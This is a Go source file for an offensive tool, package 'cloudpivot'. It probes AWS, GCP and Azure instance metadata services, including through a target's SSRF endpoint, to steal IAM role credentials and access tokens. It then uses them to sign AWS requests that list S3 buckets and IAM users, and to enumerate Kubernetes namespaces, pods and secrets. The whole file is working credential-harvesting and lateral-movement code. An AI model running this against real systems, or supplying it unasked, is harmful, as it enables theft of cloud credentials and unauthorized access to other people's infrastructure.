// Package cloudpivot probes cloud metadata identity endpoints, signs AWS API
// requests with SigV4, and enumerates S3/IAM/Kubernetes resources using
// harvested or supplied credentials.
package cloudpivot

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"encoding/xml"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"sort"
	"strings"
	"time"
)

// Credentials is a normalized cloud identity.
type Credentials struct {
	Provider        string `json:"provider"`
	AccessKeyID     string `json:"access_key_id,omitempty"`
	SecretAccessKey string `json:"secret_access_key,omitempty"`
	SessionToken    string `json:"session_token,omitempty"`
	Expiration      string `json:"expiration,omitempty"`
	Role            string `json:"role,omitempty"`
	ProjectID       string `json:"project_id,omitempty"`
	ServiceAccount  string `json:"service_account,omitempty"`
	TenantID        string `json:"tenant_id,omitempty"`
	ClientID        string `json:"client_id,omitempty"`
}

// MetadataResult is the outcome of probing an SSRF/metadata base URL.
type MetadataResult struct {
	BaseURL     string            `json:"base_url"`
	Provider    string            `json:"provider"`
	Credentials *Credentials      `json:"credentials,omitempty"`
	Identity    map[string]string `json:"identity,omitempty"`
	Raw         map[string]any    `json:"raw,omitempty"`
	Attempts    []string          `json:"attempts,omitempty"`
	Error       string            `json:"error,omitempty"`
}

// ProbeMetadata probes AWS IMDS, GCP metadata, and Azure IMDS relative to
// baseURL (default http://169.254.169.254 for AWS/Azure; pass the target's
// SSRF base when pivoting through a proxy endpoint).
func ProbeMetadata(ctx context.Context, client *http.Client, baseURL, provider string) MetadataResult {
	res := MetadataResult{BaseURL: baseURL, Provider: strings.ToLower(strings.TrimSpace(provider))}
	if baseURL == "" && (res.Provider == "" || res.Provider == "aws") {
		res.BaseURL = "http://169.254.169.254"
	}
	if client == nil {
		client = &http.Client{Timeout: 10 * time.Second}
	}
	if res.BaseURL != "" && !strings.HasPrefix(res.BaseURL, "http://") && !strings.HasPrefix(res.BaseURL, "https://") {
		res.Error = "base URL must be http(s)"
		return res
	}
	base := strings.TrimRight(res.BaseURL, "/")
	order := []string{res.Provider}
	if res.Provider == "" {
		order = []string{"aws", "gcp", "azure"}
	}
	for _, p := range order {
		switch p {
		case "aws":
			if c, ident, raw, attempts, ok := probeAWS(ctx, client, base); ok {
				res.Provider, res.Credentials, res.Identity, res.Raw, res.Attempts = "aws", c, ident, raw, attempts
				return res
			} else {
				res.Attempts = append(res.Attempts, attempts...)
			}
		case "gcp":
			if c, ident, raw, attempts, ok := probeGCP(ctx, client, base); ok {
				res.Provider, res.Credentials, res.Identity, res.Raw, res.Attempts = "gcp", c, ident, raw, attempts
				return res
			} else {
				res.Attempts = append(res.Attempts, attempts...)
			}
		case "azure":
			if c, ident, raw, attempts, ok := probeAzure(ctx, client, base); ok {
				res.Provider, res.Credentials, res.Identity, res.Raw, res.Attempts = "azure", c, ident, raw, attempts
				return res
			} else {
				res.Attempts = append(res.Attempts, attempts...)
			}
		default:
			res.Error = "unknown provider " + p
			return res
		}
	}
	if res.Error == "" {
		res.Error = "no cloud metadata endpoint responded with credentials"
	}
	return res
}

func getJSON(ctx context.Context, client *http.Client, method, u string, headers map[string]string) (int, []byte, http.Header, error) {
	req, err := http.NewRequestWithContext(ctx, method, u, nil)
	if err != nil {
		return 0, nil, nil, err
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := client.Do(req)
	if err != nil {
		return 0, nil, nil, err
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return resp.StatusCode, b, resp.Header, err
}

func probeAWS(ctx context.Context, client *http.Client, base string) (*Credentials, map[string]string, map[string]any, []string, bool) {
	var attempts []string
	// IMDSv2 token (fall back to IMDSv1 if token endpoint fails).
	token := ""
	uToken := base + "/latest/api/token"
	req, _ := http.NewRequestWithContext(ctx, http.MethodPut, uToken, nil)
	req.Header.Set("X-aws-ec2-metadata-token-ttl-seconds", "21600")
	if resp, err := client.Do(req); err == nil {
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
		resp.Body.Close()
		attempts = append(attempts, fmt.Sprintf("PUT %s -> %d", uToken, resp.StatusCode))
		if resp.StatusCode == 200 {
			token = strings.TrimSpace(string(b))
		}
	} else {
		attempts = append(attempts, "PUT "+uToken+" -> "+err.Error())
	}
	hdrs := map[string]string{}
	if token != "" {
		hdrs["X-aws-ec2-metadata-token"] = token
	}
	uCreds := base + "/latest/meta-data/iam/security-credentials/"
	status, body, _, err := getJSON(ctx, client, http.MethodGet, uCreds, hdrs)
	attempts = append(attempts, fmt.Sprintf("GET %s -> %d", uCreds, status))
	if err != nil || status != 200 {
		return nil, nil, nil, attempts, false
	}
	role := strings.TrimSpace(strings.Split(string(body), "\n")[0])
	if role == "" {
		return nil, nil, nil, attempts, false
	}
	uRole := strings.TrimRight(uCreds, "/") + "/" + url.PathEscape(role)
	status, body, _, err = getJSON(ctx, client, http.MethodGet, uRole, hdrs)
	attempts = append(attempts, fmt.Sprintf("GET %s -> %d", uRole, status))
	if err != nil || status != 200 {
		return nil, nil, nil, attempts, false
	}
	var raw map[string]any
	if err := json.Unmarshal(body, &raw); err != nil {
		return nil, nil, nil, attempts, false
	}
	c := &Credentials{Provider: "aws", Role: role}
	c.AccessKeyID, _ = raw["AccessKeyId"].(string)
	c.SecretAccessKey, _ = raw["SecretAccessKey"].(string)
	c.SessionToken, _ = raw["Token"].(string)
	c.Expiration, _ = raw["Expiration"].(string)
	ident := map[string]string{"role": role}
	for _, p := range []string{"/latest/meta-data/instance-id", "/latest/meta-data/ami-id", "/latest/meta-data/local-ipv4", "/latest/meta-data/hostname"} {
		if st, b, _, err := getJSON(ctx, client, http.MethodGet, base+p, hdrs); err == nil && st == 200 {
			ident[strings.TrimPrefix(p, "/latest/meta-data/")] = strings.TrimSpace(string(b))
		}
	}
	if c.AccessKeyID == "" {
		return nil, nil, nil, attempts, false
	}
	return c, ident, raw, attempts, true
}

func probeGCP(ctx context.Context, client *http.Client, base string) (*Credentials, map[string]string, map[string]any, []string, bool) {
	var attempts []string
	h := map[string]string{"Metadata-Flavor": "Google"}
	uToken := base + "/computeMetadata/v1/instance/service-accounts/default/token"
	status, body, _, err := getJSON(ctx, client, http.MethodGet, uToken, h)
	attempts = append(attempts, fmt.Sprintf("GET %s -> %d", uToken, status))
	if err != nil || status != 200 {
		return nil, nil, nil, attempts, false
	}
	var raw map[string]any
	if err := json.Unmarshal(body, &raw); err != nil {
		return nil, nil, nil, attempts, false
	}
	ident := map[string]string{}
	for key, path := range map[string]string{
		"project_id": "/computeMetadata/v1/project/project-id",
		"instance":   "/computeMetadata/v1/instance/name",
		"zone":       "/computeMetadata/v1/instance/zone",
		"account":    "/computeMetadata/v1/instance/service-accounts/default/email",
	} {
		if st, b, _, err := getJSON(ctx, client, http.MethodGet, base+path, h); err == nil && st == 200 {
			ident[key] = strings.TrimSpace(string(b))
		}
	}
	c := &Credentials{Provider: "gcp", AccessKeyID: fmt.Sprint(raw["access_token"]), Expiration: fmt.Sprint(raw["expires_in"]), ProjectID: ident["project_id"], ServiceAccount: ident["account"]}
	if strings.TrimSpace(c.AccessKeyID) == "" || c.AccessKeyID == "<nil>" {
		return nil, nil, nil, attempts, false
	}
	c.SecretAccessKey = c.AccessKeyID // GCP access token is used as bearer; keep normalized field
	return c, ident, raw, attempts, true
}

func probeAzure(ctx context.Context, client *http.Client, base string) (*Credentials, map[string]string, map[string]any, []string, bool) {
	var attempts []string
	h := map[string]string{"Metadata": "true"}
	uInst := base + "/metadata/instance?api-version=2021-02-01"
	status, body, _, err := getJSON(ctx, client, http.MethodGet, uInst, h)
	attempts = append(attempts, fmt.Sprintf("GET %s -> %d", uInst, status))
	if err != nil || status != 200 {
		return nil, nil, nil, attempts, false
	}
	var raw map[string]any
	_ = json.Unmarshal(body, &raw)
	ident := map[string]string{}
	if comp, ok := raw["compute"].(map[string]any); ok {
		if name, ok := comp["name"].(string); ok {
			ident["instance"] = name
		}
	}
	uTok := base + "/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F"
	status, body, _, err = getJSON(ctx, client, http.MethodGet, uTok, h)
	attempts = append(attempts, fmt.Sprintf("GET %s -> %d", uTok, status))
	if err != nil || status != 200 {
		return nil, nil, raw, attempts, false
	}
	var tok map[string]any
	_ = json.Unmarshal(body, &tok)
	access, _ := tok["access_token"].(string)
	if access == "" {
		return nil, nil, raw, attempts, false
	}
	c := &Credentials{Provider: "azure", AccessKeyID: access, SecretAccessKey: access, Expiration: fmt.Sprint(tok["expires_on"]), TenantID: ident["tenant"]}
	return c, ident, raw, attempts, true
}

// SigV4Sign signs req with AWS Signature Version 4.
func SigV4Sign(req *http.Request, c *Credentials, region, service string, now time.Time) error {
	if c == nil || c.AccessKeyID == "" || c.SecretAccessKey == "" {
		return errors.New("cloudpivot: AWS credentials required")
	}
	if now.IsZero() {
		now = time.Now().UTC()
	}
	if region == "" {
		region = "us-east-1"
	}
	if service == "" {
		service = "s3"
	}
	date := now.UTC().Format("20060102")
	amzDate := now.UTC().Format("20060102T150405Z")
	payloadHash := req.Header.Get("X-Amz-Content-Sha256")
	if payloadHash == "" {
		if req.Body == nil {
			payloadHash = "UNSIGNED-PAYLOAD"
		} else {
			b, _ := io.ReadAll(req.Body)
			req.Body = io.NopCloser(bytes.NewReader(b))
			h := sha256.Sum256(b)
			payloadHash = hex.EncodeToString(h[:])
		}
		req.Header.Set("X-Amz-Content-Sha256", payloadHash)
	}
	req.Header.Set("X-Amz-Date", amzDate)
	if c.SessionToken != "" {
		req.Header.Set("X-Amz-Security-Token", c.SessionToken)
	}
	host := req.URL.Host
	canonicalURI := req.URL.EscapedPath()
	if canonicalURI == "" {
		canonicalURI = "/"
	}
	q := req.URL.Query()
	keys := make([]string, 0, len(q))
	for k := range q {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	var qparts []string
	for _, k := range keys {
		vals := append([]string(nil), q[k]...)
		sort.Strings(vals)
		for _, v := range vals {
			qparts = append(qparts, awsEscape(k)+"="+awsEscape(v))
		}
	}
	canonicalQuery := strings.Join(qparts, "&")
	var headerNames []string
	headerValues := map[string]string{}
	for k, vs := range req.Header {
		lk := strings.ToLower(strings.TrimSpace(k))
		if lk == "authorization" || lk == "user-agent" || lk == "content-length" {
			continue
		}
		if lk == "host" {
			continue
		}
		headerNames = append(headerNames, lk)
		headerValues[lk] = strings.Join(strings.Fields(strings.Join(vs, ",")), ",")
	}
	headerNames = append(headerNames, "host")
	headerValues["host"] = host
	sort.Strings(headerNames)
	var canonicalHeaders strings.Builder
	for _, h := range headerNames {
		canonicalHeaders.WriteString(h + ":" + headerValues[h] + "\n")
	}
	signedHeaders := strings.Join(headerNames, ";")
	canonicalRequest := strings.Join([]string{
		req.Method, canonicalURI, canonicalQuery, canonicalHeaders.String(), signedHeaders, payloadHash,
	}, "\n")
	crHash := sha256.Sum256([]byte(canonicalRequest))
	scope := date + "/" + region + "/" + service + "/aws4_request"
	stringToSign := "AWS4-HMAC-SHA256\n" + amzDate + "\n" + scope + "\n" + hex.EncodeToString(crHash[:])
	kDate := hmacSHA256([]byte("AWS4"+c.SecretAccessKey), date)
	kRegion := hmacSHA256(kDate, region)
	kService := hmacSHA256(kRegion, service)
	kSigning := hmacSHA256(kService, "aws4_request")
	sig := hmacSHA256(kSigning, stringToSign)
	req.Header.Set("Authorization", fmt.Sprintf("AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s",
		c.AccessKeyID, scope, signedHeaders, hex.EncodeToString(sig)))
	return nil
}

func hmacSHA256(key []byte, data string) []byte {
	m := hmac.New(sha256.New, key)
	m.Write([]byte(data))
	return m.Sum(nil)
}

func awsEscape(s string) string {
	return strings.ReplaceAll(url.QueryEscape(s), "+", "%20")
}

// S3Bucket is one bucket returned by ListBuckets.
type S3Bucket struct {
	Name         string `xml:"Name" json:"name"`
	CreationDate string `xml:"CreationDate" json:"creation_date,omitempty"`
}

// S3Result is the result of S3 enumeration.
type S3Result struct {
	Endpoint string     `json:"endpoint"`
	Status   int        `json:"status"`
	Buckets  []S3Bucket `json:"buckets,omitempty"`
	Error    string     `json:"error,omitempty"`
}

// ListS3Buckets calls the S3 ListBuckets API with SigV4 against endpoint.
func ListS3Buckets(ctx context.Context, client *http.Client, endpoint string, creds *Credentials, region string) S3Result {
	res := S3Result{Endpoint: endpoint}
	if client == nil {
		client = &http.Client{Timeout: 20 * time.Second}
	}
	u := strings.TrimRight(endpoint, "/") + "/?Action=ListBuckets"
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
	if err != nil {
		res.Error = err.Error()
		return res
	}
	if err := SigV4Sign(req, creds, region, "s3", time.Now().UTC()); err != nil {
		res.Error = err.Error()
		return res
	}
	resp, err := client.Do(req)
	if err != nil {
		res.Error = err.Error()
		return res
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 2<<20))
	res.Status = resp.StatusCode
	if resp.StatusCode != 200 {
		res.Error = fmt.Sprintf("HTTP %d: %s", resp.StatusCode, strings.TrimSpace(string(b)))
		return res
	}
	var doc struct {
		Buckets struct {
			Bucket []S3Bucket `xml:"Bucket"`
		} `xml:"Buckets"`
		Error *struct {
			Code    string `xml:"Code"`
			Message string `xml:"Message"`
		} `xml:"Error"`
	}
	if xml.Unmarshal(b, &doc) == nil {
		res.Buckets = doc.Buckets.Bucket
		if doc.Error != nil && len(res.Buckets) == 0 {
			res.Error = doc.Error.Code + ": " + doc.Error.Message
		}
	}
	return res
}

// IAMUser is one IAM user from ListUsers.
type IAMUser struct {
	UserName         string `xml:"UserName"`
	ARN              string `xml:"Arn"`
	CreateDate       string `xml:"CreateDate"`
	PasswordLastUsed string `xml:"PasswordLastUsed,omitempty"`
}

// IAMResult is the result of IAM ListUsers.
type IAMResult struct {
	Endpoint string    `json:"endpoint"`
	Status   int       `json:"status"`
	Users    []IAMUser `json:"users,omitempty"`
	Error    string    `json:"error,omitempty"`
}

// ListIAMUsers calls IAM ListUsers with SigV4 against endpoint.
func ListIAMUsers(ctx context.Context, client *http.Client, endpoint string, creds *Credentials, region string) IAMResult {
	res := IAMResult{Endpoint: endpoint}
	if client == nil {
		client = &http.Client{Timeout: 20 * time.Second}
	}
	u := strings.TrimRight(endpoint, "/") + "/?Action=ListUsers&Version=2010-05-08"
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
	if err != nil {
		res.Error = err.Error()
		return res
	}
	if err := SigV4Sign(req, creds, region, "iam", time.Now().UTC()); err != nil {
		res.Error = err.Error()
		return res
	}
	resp, err := client.Do(req)
	if err != nil {
		res.Error = err.Error()
		return res
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 2<<20))
	res.Status = resp.StatusCode
	if resp.StatusCode != 200 {
		res.Error = fmt.Sprintf("HTTP %d: %s", resp.StatusCode, strings.TrimSpace(string(b)))
		return res
	}
	var doc struct {
		Members struct {
			Member []IAMUser `xml:"member"`
		} `xml:"ListUsersResponse>ListUsersResult"`
	}
	// XML namespaces make nested struct unmarshal brittle; decode generically too.
	_ = xml.Unmarshal(b, &doc)
	res.Users = doc.Members.Member
	if len(res.Users) == 0 {
		res.Users = extractIAMUsers(b)
	}
	return res
}

func extractIAMUsers(b []byte) []IAMUser {
	dec := xml.NewDecoder(bytes.NewReader(b))
	var out []IAMUser
	var cur *IAMUser
	for {
		tok, err := dec.Token()
		if err != nil {
			break
		}
		switch t := tok.(type) {
		case xml.StartElement:
			if t.Name.Local == "member" {
				cur = &IAMUser{}
			} else if cur != nil {
				var val string
				if err := dec.DecodeElement(&val, &t); err == nil {
					switch t.Name.Local {
					case "UserName":
						cur.UserName = val
					case "Arn":
						cur.ARN = val
					case "CreateDate":
						cur.CreateDate = val
					case "PasswordLastUsed":
						cur.PasswordLastUsed = val
					}
				}
			}
		case xml.EndElement:
			if t.Name.Local == "member" && cur != nil {
				if cur.UserName != "" || cur.ARN != "" {
					out = append(out, *cur)
				}
				cur = nil
			}
		}
	}
	return out
}

// K8sResult is a Kubernetes API enumeration result.
type K8sResult struct {
	APIServer  string   `json:"api_server"`
	Status     int      `json:"status"`
	Version    string   `json:"version,omitempty"`
	Namespaces []string `json:"namespaces,omitempty"`
	PodCount   int      `json:"pod_count,omitempty"`
	Pods       []string `json:"pods,omitempty"`
	Secrets    int      `json:"secrets,omitempty"`
	Error      string   `json:"error,omitempty"`
}

// ProbeKubernetes enumerates namespaces, pods and secret names using a token.
func ProbeKubernetes(ctx context.Context, client *http.Client, apiServer, token string, headers map[string]string) K8sResult {
	res := K8sResult{APIServer: apiServer}
	if client == nil {
		client = &http.Client{Timeout: 20 * time.Second}
	}
	base := strings.TrimRight(apiServer, "/")
	h := map[string]string{}
	for k, v := range headers {
		h[k] = v
	}
	if token != "" {
		h["Authorization"] = "Bearer " + token
	}
	fetch := func(path string) (int, []byte, error) {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, base+path, nil)
		if err != nil {
			return 0, nil, err
		}
		for k, v := range h {
			req.Header.Set(k, v)
		}
		resp, err := client.Do(req)
		if err != nil {
			return 0, nil, err
		}
		defer resp.Body.Close()
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 2<<20))
		return resp.StatusCode, b, nil
	}
	status, body, err := fetch("/api/v1")
	if err != nil {
		res.Error = err.Error()
		return res
	}
	res.Status = status
	if status != 200 {
		res.Error = fmt.Sprintf("HTTP %d: %s", status, strings.TrimSpace(string(body)))
		return res
	}
	var vdoc struct {
		ServerVersion struct {
			GitVersion string `json:"gitVersion"`
		} `json:"serverVersion"`
	}
	_ = json.Unmarshal(body, &vdoc)
	res.Version = vdoc.ServerVersion.GitVersion
	status, body, err = fetch("/api/v1/namespaces")
	if err == nil && status == 200 {
		var doc struct {
			Items []struct {
				Metadata struct {
					Name string `json:"name"`
				} `json:"metadata"`
			} `json:"items"`
		}
		if json.Unmarshal(body, &doc) == nil {
			for _, it := range doc.Items {
				if it.Metadata.Name != "" {
					res.Namespaces = append(res.Namespaces, it.Metadata.Name)
				}
			}
			sort.Strings(res.Namespaces)
		}
	}
	status, body, err = fetch("/api/v1/pods")
	if err == nil && status == 200 {
		var doc struct {
			Items []struct {
				Metadata struct {
					Name      string `json:"name"`
					Namespace string `json:"namespace"`
				} `json:"metadata"`
			} `json:"items"`
		}
		if json.Unmarshal(body, &doc) == nil {
			res.PodCount = len(doc.Items)
			for _, it := range doc.Items {
				if len(res.Pods) < 100 && it.Metadata.Name != "" {
					res.Pods = append(res.Pods, it.Metadata.Namespace+"/"+it.Metadata.Name)
				}
			}
		}
	}
	status, body, err = fetch("/api/v1/secrets")
	if err == nil && status == 200 {
		var doc struct {
			Items []any `json:"items"`
		}
		if json.Unmarshal(body, &doc) == nil {
			res.Secrets = len(doc.Items)
		}
	}
	return res
}
